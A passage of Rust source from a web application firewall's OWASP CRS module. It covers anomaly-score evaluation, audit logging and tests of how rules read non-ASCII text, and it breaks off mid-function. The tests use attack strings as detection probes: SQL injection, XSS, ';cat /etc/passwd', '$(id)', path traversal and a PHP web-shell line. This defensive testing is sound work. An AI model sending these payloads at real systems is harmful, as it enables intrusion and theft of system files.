    /// Pre-scoring behaviour: the first rule that matches decides, and nothing
    /// accumulates.
    ///
    /// Shared by both phases' `anomaly_scoring = false` escape hatch. Records
    /// the audit block itself — including the record-only matches walked past on
    /// the way — so the caller only has to render a verdict.
    ///
    /// `deadline` is checked before every rule, as in [`Self::evaluate_rules`];
    /// a walk it stops records no audit block, because it decided nothing.
    #[allow(clippy::too_many_arguments)]
    fn first_match<'r>(
        &self,
        rules: &'r [CompiledRule],
        view: &RequestView<'_>,
        paranoia: u8,
        states: Option<&[RuleState]>,
        mut memo: Option<&mut CrsHeadMemo>,
        mut deadline: Option<&mut CrsBodyDeadline<'_>>,
        ctx: &RequestCtx,
        phase: ScorePhase,
    ) -> Option<&'r CompiledRule> {
        let mut contributions: Vec<Contribution<'r>> = Vec::new();
        let mut hit = None;
        for (position, rule) in rules.iter().enumerate() {
            let state = states.and_then(|s| s.get(position)).copied().unwrap_or_default();
            if state == RuleState::Disabled || rule.paranoia > paranoia {
                continue;
            }
            if deadline.as_deref_mut().is_some_and(CrsBodyDeadline::reached) {
                break;
            }
            if !rule.matches_memo(position, view, memo.as_deref_mut()) {
                continue;
            }
            // Record-only means record-only in this mode too: without the
            // `scored` flag a `log` rule would decide the request, which is the
            // opposite of what it asks for.
            let record_only = state == RuleState::LogOnly || rule.action == RuleAction::Log;
            contributions.push(Contribution {
                id: &rule.id,
                crs_id: rule.crs_id,
                name: &rule.name,
                severity: rule.severity,
                score: 0,
                scored: !record_only,
            });
            if !record_only {
                hit = Some(rule);
                break;
            }
        }
        if hit.is_none() && deadline.as_deref().is_some_and(CrsBodyDeadline::is_reached) {
            return None;
        }
        self.record_audit(
            ctx,
            &contributions,
            ScoreVerdict {
                score: 0,
                threshold: 0,
                paranoia,
                reached_threshold: hit.is_some(),
                phase,
            },
        );
        hit
    }

    /// Hand one request's rule hits to the audit log, if one is attached.
    ///
    /// Both halves of the verdict go through here — the rules that fired and
    /// whether the total reached the threshold — because the sub-threshold case
    /// is precisely the one no other log records today.
    ///
    /// Record-only matches (`action: log`, or a rule an operator downgraded)
    /// are written here too, with `score 0`. That is the only place they appear:
    /// they contribute to no verdict, so without this line an operator watching
    /// a rule "in log mode" would be watching nothing at all.
    fn record_audit(&self, ctx: &RequestCtx, contributions: &[Contribution<'_>], verdict: ScoreVerdict) {
        let Some(sink) = self.audit.as_ref() else {
            return;
        };
        let hits: Vec<RuleHit<'_>> = contributions
            .iter()
            .map(|c| RuleHit {
                crs_id: c.crs_id,
                rule_ref: c.id,
                name: c.name,
                severity: c.severity.label(),
                score: c.score,
            })
            .collect();
        sink.record_rule_hits(ctx, &hits, verdict);
    }
}

/// The matches that actually moved the score.
///
/// Record-only matches are deliberately excluded from every operator-facing
/// count and from the leader choice: a rule that contributed nothing did not
/// block the request and must not be named as the reason it was blocked.
fn scored<'a, 'r>(contributions: &'a [Contribution<'r>]) -> impl Iterator<Item = &'a Contribution<'r>> {
    contributions.iter().filter(|c| c.scored)
}

/// How many rules contributed to the score.
fn scored_count(contributions: &[Contribution<'_>]) -> usize {
    scored(contributions).count()
}

/// Render the contributing rules for the block `detail`, capped at
/// [`MAX_NAMED_CONTRIBUTORS`] with the elision spelled out.
fn render_contributions(contributions: &[Contribution<'_>]) -> String {
    let total = scored_count(contributions);
    let mut rendered = scored(contributions)
        .take(MAX_NAMED_CONTRIBUTORS)
        .map(|c| format!("{} {} +{} ({})", c.id, c.severity.label(), c.score, c.name))
        .collect::<Vec<_>>()
        .join("; ");
    if let Some(hidden) = total.checked_sub(MAX_NAMED_CONTRIBUTORS)
        && hidden > 0
    {
        let _ = write!(rendered, "; and {hidden} more");
    }
    rendered
}

/// The heaviest scoring contributor, ties going to the earliest in load order.
///
/// `max_by_key` would hand back the *last* maximum and silently renumber the
/// verdict of every request where two rules of equal severity match.
fn leading_contributor<'a, 'r>(contributions: &'a [Contribution<'r>]) -> Option<&'a Contribution<'r>> {
    scored(contributions).fold(None, |best, candidate| match best {
        Some(best) if best.score >= candidate.score => Some(best),
        _ => Some(candidate),
    })
}

impl Check for OWASPCheck {
    /// Forwards to the inherent [`OWASPCheck::check`].
    ///
    /// The decision lives on the inherent method rather than here because
    /// `OWASPCheck` implements **both** [`Check`] and [`ResponseCheck`], and two
    /// traits in scope offering `check` make every `owasp.check(&request_ctx)`
    /// call site ambiguous. An inherent method wins method resolution outright,
    /// so the request phase keeps reading the way it always did and the response
    /// phase is reached explicitly through `ResponseCheck::check`.
    fn check(&self, ctx: &RequestCtx) -> Option<DetectionResult> {
        Self::check(self, ctx)
    }
}

impl OWASPCheck {
    /// Decide the request the way upstream CRS decides it: accumulate an
    /// anomaly score across every rule that matches, then compare the total
    /// against the threshold (`REQUEST-949-BLOCKING-EVALUATION.conf`, rule
    /// `949110`).
    ///
    /// # Relationship to the other phases
    ///
    /// The score is **local to this check**. Lane 1's detectors (`sql_injection`,
    /// `xss`, `rce`, `dir_traversal`, …) are not CRS rules, carry no CRS
    /// severity, and keep their own first-match-wins semantics in
    /// `engine.rs`; nothing here reads or writes their verdicts, and a Lane 1
    /// block still short-circuits before this check is reached. The change is
    /// confined to how the OWASP phase turns its own matches into one verdict.
    ///
    /// # Relationship to the header / body phases
    ///
    /// `engine.rs` runs this check twice per request — once with the headers
    /// and once with the body populated — and the score is computed
    /// independently each time. That is not a lost accumulation: the body-phase
    /// pass re-evaluates every rule the header-phase pass evaluated, over a
    /// strictly larger request, so its score is at least the header-phase
    /// score. Carrying a running total between the two would double-count every
    /// header-surface rule.
    pub fn check(&self, ctx: &RequestCtx) -> Option<DetectionResult> {
        self.check_with_body(ctx, None, None, None)
    }

    /// Whether a result of [`Self::check_with_body`] belongs in the community
    /// feed.
    ///
    /// A strict multipart refusal does not, as the structured-body refusal
    /// `BODY-200002` does not: it says the envelope is ambiguous, not that it
    /// carries an attack, and a client bug (a hand-set multipart
    /// `Content-Type` without its boundary) produces one as readily as an
    /// evasion does. Reported, it would put the addresses of broken clients in
    /// a shared blocklist.
    pub(crate) fn reports_to_community(result: &DetectionResult) -> bool {
        result.rule_id.as_deref() != Some(MULTIPART_STRICT_RULE_ID)
    }

    /// The [`CrsHeadMemo`] key of `ctx` for this rule list.
    ///
    /// Covers everything a rule's head part can read — the method, the raw
    /// path and query, `content_length` and every header name and value, in
    /// sorted order so the map's iteration order does not matter — plus the
    /// request id, so a memo never carries over from one request to another
    /// even when two heads are identical, and [`Self::generation`].
    ///
    /// It guards against engine steps that change the head between phases;
    /// it is not an adversarial boundary, since a client cannot change the
    /// head between body windows.
    fn head_fingerprint(&self, ctx: &RequestCtx) -> u64 {
        let mut hasher = self.head_hasher.build_hasher();
        self.generation.hash(&mut hasher);
        ctx.req_id.hash(&mut hasher);
        ctx.method.hash(&mut hasher);
        ctx.path.hash(&mut hasher);
        ctx.query.hash(&mut hasher);
        ctx.content_length.hash(&mut hasher);
        let mut headers: Vec<(&String, &String)> = ctx.headers.iter().collect();
        headers.sort_unstable();
        headers.len().hash(&mut hasher);
        for (name, value) in headers {
            name.hash(&mut hasher);
            value.hash(&mut hasher);
        }
        hasher.finish()
    }

    /// [`Self::check`] for one body window, with the structured-body scanner's
    /// members for that window (`None` parses the preview on its own) and the
    /// window's place in the body (`None`: the preview starts the body).
    ///
    /// `memo` is the request's [`CrsHeadMemo`], kept by the caller from the
    /// header phase through the last body window. With it, the head part of
    /// each rule ([`RuleSplit`]) is evaluated once per request instead of once
    /// per evaluation; the verdict, the score and the audit record are the
    /// same either way. `None` evaluates every rule in full.
    pub(crate) fn check_with_body(
        &self,
        ctx: &RequestCtx,
        body: Option<body_processors::StructuredWindow>,
        window: Option<BodyWindow>,
        memo: Option<&mut CrsHeadMemo>,
    ) -> Option<DetectionResult> {
        self.check_with_body_deadline(ctx, body, window, memo, None)
    }

    /// [`Self::check_with_body`] under the request's CRS body budget (B56):
    /// `deadline` is checked before the window and before every rule. When
    /// it is reached the evaluation stops, and the request is refused with
    /// `CRS-LIMIT-001` unless what was evaluated already settled the verdict
    /// (a `deny` rule, or a score at the threshold): an unfinished evaluation
    /// never allows. `None` evaluates without a budget.
    pub(crate) fn check_with_body_deadline(
        &self,
        ctx: &RequestCtx,
        body: Option<body_processors::StructuredWindow>,
        window: Option<BodyWindow>,
        memo: Option<&mut CrsHeadMemo>,
        mut deadline: Option<&mut CrsBodyDeadline<'_>>,
    ) -> Option<DetectionResult> {
        if !ctx.host_config.defense_config.owasp_set {
            return None;
        }
        if let Some(deadline) = deadline.as_deref_mut()
            && deadline.reached()
        {
            return deadline.refusal();
        }

        // Use paranoia level from defense config (default 1)
        let paranoia = ctx.host_config.defense_config.owasp_paranoia;

        // Normalise each request surface once, not once per rule: every rule
        // that reads the query reads the same decoded query.
        let view = RequestView::with_window(ctx, body, window);

        // A multipart body that fails strict validation is refused before any
        // rule reads it, as `ModSecurity`'s rule 200003 is evaluated at the
        // start of the body phase: which envelope the rules would read is the
        // very thing in doubt.
        //
        // Under `log_only_mode` the request goes on whatever this returns, so
        // each error is logged once per request and the rules read every
        // window after it: the scanner hands a body-level error over once,
        // and a header-level one, which every window shows, is logged by the
        // buffer that starts the body ([`multipart::strict_refusal`] decides
        // both). Blocking, every window refuses it.
        //
        // Logging, the window that holds the error is read by the rules too,
        // as `ModSecurity` in `DetectionOnly` goes on with the phase after
        // 200003: its audit lines are written, 200003's first, and the
        // refusal stays the window's result.
        if let Some(error) = view.multipart_error {
            let refusal = multipart_strict_detection(ctx, error);
            if !ctx.host_config.log_only_mode {
                return Some(refusal);
            }
            self.record_strict_audit(ctx, paranoia, error.0);
            let _ = self.rules_verdict(ctx, &view, paranoia, memo, deadline);
            return Some(refusal);
        }
        self.rules_verdict(ctx, &view, paranoia, memo, deadline)
    }

    /// 200003 in the rule-hit audit log, the line `ModSecurity` writes for a
    /// strict multipart error, so a `log_only` host's audit tooling sees the
    /// refusal next to the rules that read the window.
    fn record_strict_audit(&self, ctx: &RequestCtx, paranoia: u8, error: StrictError) {
        let Some(sink) = self.audit.as_ref() else {
            return;
        };
        let name = format!("{MULTIPART_STRICT_RULE_NAME} ({})", error.label());
        let hit = RuleHit {
            crs_id: Some(MULTIPART_STRICT_CRS_ID),
            rule_ref: MULTIPART_STRICT_RULE_ID,
            name: &name,
            severity: Severity::Critical.label(),
            score: 0,
        };
        let verdict = ScoreVerdict {
            score: 0,
            threshold: self.scoring.inbound_threshold,
            paranoia,
            reached_threshold: false,
            phase: ScorePhase::Inbound,
        };
        sink.record_rule_hits(ctx, &[hit], verdict);
    }

    /// The rules' verdict on `view`, with their audit lines, under the CRS
    /// body budget `deadline` (see [`Self::check_with_body_deadline`]).
    fn rules_verdict(
        &self,
        ctx: &RequestCtx,
        view: &RequestView<'_>,
        paranoia: u8,
        mut memo: Option<&mut CrsHeadMemo>,
        mut deadline: Option<&mut CrsBodyDeadline<'_>>,
    ) -> Option<DetectionResult> {
        // One wait-free load. `None` — no operator override anywhere, the
        // shipped state — leaves the loops below byte-for-byte what they were.
        let overrides = self.overrides.load();
        let states = overrides
            .as_ref()
            .map(|snapshot| snapshot.for_host(&ctx.host_config.code).request.as_ref());

        if let Some(memo) = memo.as_deref_mut() {
            memo.bind(self.head_fingerprint(ctx), self.rules.len());
        }

        if !self.scoring.enabled {
            // Escape hatch: pre-scoring behaviour, first match wins.
            let Some(rule) = self.first_match(
                &self.rules,
                view,
                paranoia,
                states,
                memo,
                deadline.as_deref_mut(),
                ctx,
                ScorePhase::Inbound,
            ) else {
                return deadline.and_then(CrsBodyDeadline::refusal);
            };
            return Some(DetectionResult {
                rule_id: Some(rule.id.clone()),
                rule_name: rule.name.clone(),
                phase: Phase::Owasp,
                detail: format!("OWASP rule {} triggered ({})", rule.id, rule.name),
            });
        }

        let (score, contributions) = match self.evaluate(view, paranoia, states, memo, deadline.as_deref_mut()) {
            Evaluation::Denied { rule, contributions } => {
                self.record_audit(
                    ctx,
                    &contributions,
                    ScoreVerdict {
                        score: 0,
                        threshold: self.scoring.inbound_threshold,
                        paranoia,
                        reached_threshold: true,
                        phase: ScorePhase::Inbound,
                    },
                );
                return Some(DetectionResult {
                    rule_id: Some(rule.id.clone()),
                    rule_name: rule.name.clone(),
                    phase: Phase::Owasp,
                    detail: format!(
                        "OWASP rule {} triggered with action=deny ({}) — blocked unconditionally, \
                         outside the anomaly score",
                        rule.id, rule.name
                    ),
                });
            }
            Evaluation::Scored { score, contributions } => (score, contributions),
        };

        let threshold = self.scoring.inbound_threshold;
        // An evaluation the body budget stopped below the threshold settled
        // nothing (B56).
        if score < threshold
            && let Some(refusal) = deadline.and_then(CrsBodyDeadline::refusal)
        {
            return Some(refusal);
        }
        self.record_audit(
            ctx,
            &contributions,
            ScoreVerdict {
                score,
                threshold,
                paranoia,
                reached_threshold: score >= threshold,
                phase: ScorePhase::Inbound,
            },
        );
        if score < threshold {
            // The negative case needs to be as legible as the positive one: an
            // operator chasing a miss has to be able to see that rules *did*
            // fire and how far short they fell.
            let contributed = scored_count(&contributions);
            if contributed > 0 {
                debug!(
                    "OWASP CRS inbound anomaly score {score} is below the threshold {threshold} at \
                     paranoia {paranoia}: allowed. {contributed} rule(s) contributed: {}",
                    render_contributions(&contributions)
                );
            }
            return None;
        }

        // Name the heaviest contributor: it is the most useful single answer to
        // "what got me blocked", it is what the block page renders, and it keeps
        // a per-rule verdict meaningful. The full account lives in `detail`.
        let leader = leading_contributor(&contributions).map(|c| (c.id.to_owned(), c.name.to_owned()));
        let (rule_id, rule_name) =
            leader.unwrap_or_else(|| ("CRS-949110".to_owned(), "Inbound Anomaly Score Exceeded".to_owned()));

        Some(DetectionResult {
            rule_id: Some(rule_id),
            rule_name,
            phase: Phase::Owasp,
            detail: format!(
                "OWASP CRS inbound anomaly score {score} reached the threshold {threshold} at \
                 paranoia {paranoia} (CRS-949110); {} rule(s) contributed: {}",
                scored_count(&contributions),
                render_contributions(&contributions)
            ),
        })
    }
}

impl ResponseCheck for OWASPCheck {
    /// Decide one response window the way upstream CRS decides it: accumulate an
    /// **outbound** anomaly score across the `RESPONSE-95x` rules that match,
    /// then compare the total against `tx.outbound_anomaly_score_threshold`
    /// (`RESPONSE-959-BLOCKING-EVALUATION.conf`, rule `959100`).
    ///
    /// # Why this is not the inbound logic with a different rule list
    ///
    /// It is easy to reach for [`Check::check`]'s decision here and wrong twice
    /// over.
    ///
    /// * **The threshold is a different number.** Upstream initialises
    ///   `tx.inbound_anomaly_score_threshold` to 5 and
    ///   `tx.outbound_anomaly_score_threshold` to 4
    ///   (`REQUEST-901-INITIALIZATION.conf`), and `959100` compares against the
    ///   latter. Reusing 5 would silently under-enforce every `ERROR` response
    ///   rule, which is 15 of the 58.
    /// * **The accumulator is separate.** Rules `950130`…`956110` only ever
    ///   `setvar:'tx.outbound_anomaly_score_plN=+…'`; not one of them is
    ///   `deny`. Treating each of them as its own verdict — which is what
    ///   evaluating them under the request-phase first-match rule would do —
    ///   would make prx-waf strictly more aggressive than upstream on exactly
    ///   the phase where a false positive breaks a page the origin considers
    ///   correct.
    ///
    /// # Scope of one call
    ///
    /// The gateway calls this once per inspection window, so the score is a
    /// per-window total, not a per-response one. For a response inside the
    /// 64 KiB window that is the same thing; for a larger one, two rules that
    /// match in two different windows are not summed. Widening that would need
    /// the trait to carry per-response state, and the alternative — summing
    /// across windows without it — is not expressible. A single rule that
    /// reaches the threshold alone (every `ERROR`/`CRITICAL` response rule, with
    /// the shipped weights) is unaffected.
    fn check(&self, ctx: &ResponseCtx) -> Option<DetectionResult> {
        // Cheapest possible exits first: a build with no response rules, or a
        // host that has CRS switched off, must cost one comparison.
        if self.response_rules.is_empty() {
            return None;
        }
        let request = &ctx.request;
        if !request.host_config.defense_config.owasp_set {
            return None;
        }
        let paranoia = request.host_config.defense_config.owasp_paranoia;
        let view = RequestView::for_response(ctx);

        // Response rules carry their own override slice; the scope is still the
        // request's host, because that is the only host a response has.
        let overrides = self.overrides.load();
        let states = overrides
            .as_ref()
            .map(|snapshot| snapshot.for_host(&request.host_config.code).response.as_ref());

        if !self.scoring.enabled {
            // Escape hatch, matching the request phase: first match wins.
            let rule = self.first_match(
                &self.response_rules,
                &view,
                paranoia,
                states,
                None,
                None,
                request,
                ScorePhase::Outbound,
            )?;
            return Some(DetectionResult {
                rule_id: Some(rule.id.clone()),
                rule_name: rule.name.clone(),
                phase: Phase::Owasp,
                detail: format!("OWASP response rule {} triggered ({})", rule.id, rule.name),
            });
        }

        let evaluation = self.evaluate_rules(&self.response_rules, &view, paranoia, states, None, None);
        let (score, contributions) = match evaluation {
            Evaluation::Denied { rule, contributions } => {
                self.record_audit(
                    request,
                    &contributions,
                    ScoreVerdict {
                        score: 0,
                        threshold: self.scoring.outbound_threshold,
                        paranoia,
                        reached_threshold: true,
                        phase: ScorePhase::Outbound,
                    },
                );
                return Some(DetectionResult {
                    rule_id: Some(rule.id.clone()),
                    rule_name: rule.name.clone(),
                    phase: Phase::Owasp,
                    detail: format!(
                        "OWASP response rule {} triggered with action=deny ({}) — condemned \
                         unconditionally, outside the anomaly score",
                        rule.id, rule.name
                    ),
                });
            }
            Evaluation::Scored { score, contributions } => (score, contributions),
        };

        let threshold = self.scoring.outbound_threshold;
        self.record_audit(
            request,
            &contributions,
            ScoreVerdict {
                score,
                threshold,
                paranoia,
                reached_threshold: score >= threshold,
                phase: ScorePhase::Outbound,
            },
        );
        if score < threshold {
            let contributed = scored_count(&contributions);
            if contributed > 0 {
                debug!(
                    "OWASP CRS outbound anomaly score {score} is below the threshold {threshold} at \
                     paranoia {paranoia}: response delivered. {contributed} rule(s) contributed: {}",
                    render_contributions(&contributions)
                );
            }
            return None;
        }

        // Same leader rule as the request phase, and the same tie-break: first
        // in load order, so a verdict does not renumber itself between releases.
        let leader = leading_contributor(&contributions).map(|c| (c.id.to_owned(), c.name.to_owned()));
        let (rule_id, rule_name) =
            leader.unwrap_or_else(|| ("CRS-959100".to_owned(), "Outbound Anomaly Score Exceeded".to_owned()));

        Some(DetectionResult {
            rule_id: Some(rule_id),
            rule_name,
            phase: Phase::Owasp,
            detail: format!(
                "OWASP CRS outbound anomaly score {score} reached the threshold {threshold} at \
                 paranoia {paranoia} (CRS-959100) on response status {}{}; {} rule(s) contributed: {}",
                ctx.status,
                if ctx.body_truncated {
                    " (body truncated at the inspection ceiling)"
                } else {
                    ""
                },
                scored_count(&contributions),
                render_contributions(&contributions)
            ),
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use bytes::Bytes;
    use std::collections::{BTreeSet, HashMap};
    use std::sync::Arc;
    use waf_common::{DefenseConfig, HostConfig};

    /// Absolute path to the shipped CRS rule set (tests run with the crate
    /// directory as CWD, so the relative default does not resolve).
    fn crs_dir() -> PathBuf {
        Path::new(env!("CARGO_MANIFEST_DIR")).join("../../rules/owasp-crs")
    }

    fn crs_data_dir() -> PathBuf {
        crs_dir().join(DATA_SUBDIR)
    }

    fn make_ctx(method: &str, path: &str, content_length: u64) -> RequestCtx {
        let dc = DefenseConfig {
            owasp_set: true,
            ..DefenseConfig::default()
        };
        let host_config = Arc::new(HostConfig {
            code: "test".into(),
            host: "example.com".into(),
            defense_config: dc,
            ..HostConfig::default()
        });
        RequestCtx {
            req_id: "test".into(),
            client_ip: "1.2.3.4".parse().unwrap(),
            client_port: 0,
            method: method.into(),
            host: "example.com".into(),
            port: 80,
            path: path.into(),
            query: String::new(),
            headers: HashMap::new(),
            body_preview: Bytes::new(),
            content_length,
            is_tls: false,
            host_config,
            geo: None,
        }
    }

    fn make_ctx_with_query(query: &str) -> RequestCtx {
        let mut ctx = make_ctx("GET", "/", 0);
        ctx.query = query.into();
        ctx
    }

    /// A `POST` carrying `body` as the request body, evaluated at `paranoia`.
    fn make_ctx_with_body(body: &str, paranoia: u8) -> RequestCtx {
        let mut ctx = make_ctx("POST", "/api/save", body.len() as u64);
        ctx.body_preview = Bytes::copy_from_slice(body.as_bytes());
        let dc = DefenseConfig {
            owasp_set: true,
            owasp_paranoia: paranoia,
            ..DefenseConfig::default()
        };
        ctx.host_config = Arc::new(HostConfig {
            code: "test".into(),
            host: "example.com".into(),
            defense_config: dc,
            ..HostConfig::default()
        });
        ctx
    }

    /// A context carrying a single header (and nothing else that could match).
    fn make_ctx_with_header(name: &str, value: &str) -> RequestCtx {
        let mut ctx = make_ctx("GET", "/", 0);
        ctx.headers.insert(name.into(), value.into());
        ctx
    }

    // ── B62: ASCII class semantics ──────────────────────────────────────

    /// Every `operator: regex` value of the shipped CRS with its rule id, the
    /// chain links included.
    fn shipped_regexes() -> Vec<(String, String)> {
        let mut paths: Vec<PathBuf> = std::fs::read_dir(crs_dir())
            .expect("the shipped CRS directory")
            .flatten()
            .map(|entry| entry.path())
            .filter(|path| path.extension().and_then(OsStr::to_str) == Some("yaml"))
            .collect();
        paths.sort();
        let mut out = Vec::new();
        for path in paths {
            let set: RuleSet =
                serde_yaml::from_str(&std::fs::read_to_string(&path).expect("readable")).expect("parses");
            for rule in set.rules {
                let links = std::iter::once((rule.operator.as_str(), &rule.value))
                    .chain(rule.chain.iter().map(|link| (link.operator.as_str(), &link.value)));
                for (operator, value) in links {
                    if let ("regex", YamlValue::Str(pattern)) = (operator, value) {
                        out.push((rule.id.clone(), pattern.clone()));
                    }
                }
            }
        }
        out
    }

    /// B62: every class escape of the shipped CRS is read as ASCII, no rule is
    /// refused for it, and the rule count is what it was.
    #[test]
    fn the_shipped_crs_reads_its_class_escapes_as_ascii() {
        let regexes = shipped_regexes();
        let rewritten = regexes
            .iter()
            .filter(|(_, pattern)| ascii_classes::rewrite(pattern).expect("rewrites").is_some())
            .count();
        let check = OWASPCheck::from_directory(&crs_dir());
        let summary = check.load_summary();
        assert_eq!(regexes.len(), 282, "regex conditions in the shipped CRS");
        assert_eq!(rewritten, 155, "regex conditions holding \\b, \\w, \\d or \\s");
        assert_eq!(summary.ascii_class_patterns, rewritten);
        assert!(
            summary
                .rejected
                .iter()
                .all(|rejected| !matches!(rejected.reason, RejectReason::AsciiClasses(_))),
            "{:?}",
            summary.rejected
        );
        let unicode = ascii_classes::with_unicode_classes(|| OWASPCheck::from_directory(&crs_dir()));
        assert_eq!(unicode.load_summary().ascii_class_patterns, 0);
        assert_eq!(check.rule_count(), unicode.rule_count());
    }

    /// B62: on ASCII text the two semantics are the same, so every shipped
    /// regex with ASCII classes must find what it found before, at the same
    /// place and with the same captures, over the Lane 1 fixture corpus.
    #[test]
    fn every_shipped_regex_agrees_with_its_original_on_ascii_text() {
        let fixtures = Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/lane1");
        let mut haystacks: Vec<String> = vec![
            "1 union select password from users--".into(),
            "<script>alert(1)</script>".into(),
            ";cat /etc/passwd".into(),
            "../../../../etc/passwd".into(),
            "javascript:alert(document.cookie)".into(),
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64)".into(),
        ];
        for entry in std::fs::read_dir(&fixtures).expect("fixtures").flatten() {
            let text = std::fs::read_to_string(entry.path()).expect("readable");
            haystacks.extend(
                text.lines()
                    .filter(|line| !line.starts_with('#'))
                    .flat_map(|line| line.split('\t'))
                    .filter(|field| field.is_ascii() && !field.is_empty())
                    .map(str::to_owned),
            );
        }
        assert!(haystacks.len() > 1000, "{} haystacks", haystacks.len());
        let mut matched = 0usize;
        for (id, pattern) in shipped_regexes() {
            let Some(ascii) = ascii_classes::rewrite(&pattern).expect("rewrites") else {
                continue;
            };
            let original = Regex::new(&pattern).expect("compiles");
            let ascii = Regex::new(&ascii).expect("compiles");
            assert_eq!(original.captures_len(), ascii.captures_len(), "{id}");
            for haystack in &haystacks {
                let (before, after) = (original.captures(haystack), ascii.captures(haystack));
                let spans = |caps: Option<regex::Captures<'_>>| {
                    caps.map(|caps| caps.iter().map(|m| m.map(|m| m.range())).collect::<Vec<_>>())
                };
                let (before, after) = (spans(before), spans(after));
                matched += usize::from(before.is_some());
                assert_eq!(before, after, "{id} on {haystack:?}");
            }
        }
        assert!(
            matched > 100,
            "the corpus must exercise the patterns: {matched} matches"
        );
    }

    /// Percent-encode everything but unreserved ASCII.
    fn query_value(value: &str) -> String {
        value
            .bytes()
            .map(|b| {
                if b.is_ascii_alphanumeric() || b"-._~".contains(&b) {
                    char::from(b).to_string()
                } else {
                    format!("%{b:02X}")
                }
            })
            .collect()
    }

    /// The rules `check` matches on `value` as the query parameter `q` at
    /// `level`, and whether the request blocks.
    fn matched_rules(check: &OWASPCheck, value: &str, level: u8) -> (BTreeSet<String>, bool) {
        let ctx = make_ctx_with_query(&format!("q={}", query_value(value)));
        let view = RequestView::new(&ctx);
        let (contributions, blocked) = match check.evaluate(&view, level, None, None, None) {
            Evaluation::Denied { contributions, .. } => (contributions, true),
            Evaluation::Scored { score, contributions } => (contributions, score >= check.scoring.inbound_threshold),
        };
        (contributions.iter().map(|c| c.id.to_owned()).collect(), blocked)
    }

    /// B62 detection probes: attacks inside and glued to CJK, Cyrillic and
    /// Arabic text, prose in those scripts, and the Unicode digits and
    /// spaces the ASCII classes no longer match.
    fn b62_probes() -> Vec<(String, String)> {
        let scripts = [
            (
                "cjk",
                "日本語の文章です",
                "東京は日本の首都です。人口は約一千四百万人です。",
            ),
            (
                "cyrillic",
                "Привет мир",
                "Москва является столицей России. Население около двенадцати миллионов.",
            ),
            (
                "arabic",
                "مرحبا بالعالم",
                "القاهرة هي عاصمة مصر. يبلغ عدد سكانها حوالي عشرين مليون نسمة.",
            ),
        ];
        let payloads = [
            ("sqli-union", "' union select password from users--"),
            ("sqli-or", "1 or 1=1"),
            ("xss-script", "<script>alert(1)</script>"),
            ("xss-onerror", "<img src=x onerror=alert(1)>"),
            ("xss-js", "javascript:alert(document.cookie)"),
            ("rce-cat", ";cat /etc/passwd"),
            ("rce-subshell", "$(id)"),
            ("lfi", "../../../../etc/passwd"),
            ("php", "<?php system($_GET['c']); ?>"),
        ];
        let mut probes = Vec::new();
        for (script, text, prose) in scripts {
            probes.push((format!("{script} prose"), prose.to_owned()));
            for (name, payload) in payloads {
                probes.push((format!("{script} {name} spaced"), format!("{text} {payload} {text}")));
                probes.push((format!("{script} {name} glued"), format!("{text}{payload}{text}")));
            }
        }
        probes.push(("arabic-indic digits".into(), "١ or ١=١".into()));
        probes.push((
            "no-break spaces".into(),
            "1\u{a0}union\u{a0}select\u{a0}password\u{a0}from\u{a0}users".into(),
        ));
        probes.push((
            "ideographic spaces".into(),
            "1\u{3000}union\u{3000}select\u{3000}1".into(),
        ));
        // Latin letters with diacritics: the text of upstream's false-positive
        // test 942151-12, and a place name.
        probes.push((
            "latin prose".into(),
            "Weitere überlieferte Bezeichnungen sind Harsle (1319), Crucesignati in Herslo (1475) und Haßelt (1599)."
                .into(),
        ));
        probes.push(("latin place name".into(), "Grüße aus Köln (NRW)".into()));
        probes
    }

    /// B62: the CRS verdicts on non-ASCII text before (Unicode classes) and
    /// after (ASCII classes), at paranoia levels 1, 2 and 4. Every rule whose
    /// result changes, and every verdict that changes, is named here, each the
    /// way upstream's PCRE without UCP already reads it:
    ///
    /// * CRS-942150 and CRS-942410 (SQL function names, `\b(?:...)\W*\(`,
    ///   PL2) now find a word boundary between a non-ASCII letter and the
    ///   ASCII letters after it, so `Köln (` reads as `ln(` and `Haßelt (` as
    ///   `elt(`. That blocks the Latin probes at PL2, and the place name at
    ///   PL4; upstream's own test 942151-12 (the Latin prose) only forbids
    ///   942151, and its ftw cloud-mode run records it as the one change;
    /// * CRS-942460 (`\W{4}`, PL3, warning) now counts non-ASCII letters as
    ///   non-word characters, so four of them in a row match;
    /// * CRS-942361 (`^[\W\d]+\s*?(?:alter|union)\b`, PL2) now reads text in
    ///   another script in front of `union` as non-word characters;
    /// * CRS-942130 (`\b([0-9A-Z_a-z]+)\b...=`, PL2) now finds a word
    ///   boundary where a digit follows a letter of another script;
    /// * CRS-942190, 942260, 942360 and 942362 no longer read a no-break
    ///   space or an ideographic space as the blank between two SQL keywords.
    ///
    /// `--nocapture` prints the whole table.
    #[test]
    #[allow(clippy::print_stdout)]
    fn non_ascii_text_changes_only_the_named_rules() {
        let ascii = OWASPCheck::from_directory(&crs_dir());
        let unicode = ascii_classes::with_unicode_classes(|| OWASPCheck::from_directory(&crs_dir()));
        let mut changed = BTreeSet::new();
        let mut verdicts = Vec::new();
        println!("| probe | PL | before | after |");
        println!("|---|---|---|---|");
        for (label, value) in b62_probes() {
            for level in [1, 2, 4] {
                let (before, blocked_before) = matched_rules(&unicode, &value, level);
                let (after, blocked_after) = matched_rules(&ascii, &value, level);
                let show = |ids: &BTreeSet<String>, blocked: bool| {
                    let ids: Vec<&str> = ids.iter().map(String::as_str).collect();
                    format!("{} {}", if blocked { "block" } else { "pass" }, ids.join(" "))
                };
                println!(
                    "| {label} | {level} | {} | {} |",
                    show(&before, blocked_before),
                    show(&after, blocked_after)
                );
                for id in before.symmetric_difference(&after) {
                    let gained = after.contains(id);
                    assert!(gained || label.ends_with("spaces"), "{label} PL{level} lost {id}");
                    changed.insert(format!("{}{id}", if gained { '+' } else { '-' }));
                }
                if blocked_before != blocked_after {
                    verdicts.push(format!("{label} PL{level}: {blocked_before} -> {blocked_after}"));
                }
            }
        }
        assert_eq!(
            verdicts,
            [
                "latin prose PL2: false -> true",
                "latin place name PL2: false -> true",
                "latin place name PL4: false -> true"
            ],
            "only the named verdicts change"
        );
        assert_eq!(
            changed.iter().map(String::as_str).collect::<Vec<_>>(),
            [
                "+CRS-942130",
                "+CRS-942150",
                "+CRS-942361",
                "+CRS-942410",
                "+CRS-942460",
                "-CRS-942190",
                "-CRS-942260",
                "-CRS-942360",
                "-CRS-942362"
            ]
        );
    }

    fn single_rule_yaml(field: &str, operator: &str, value: &str) -> String {
        format!(
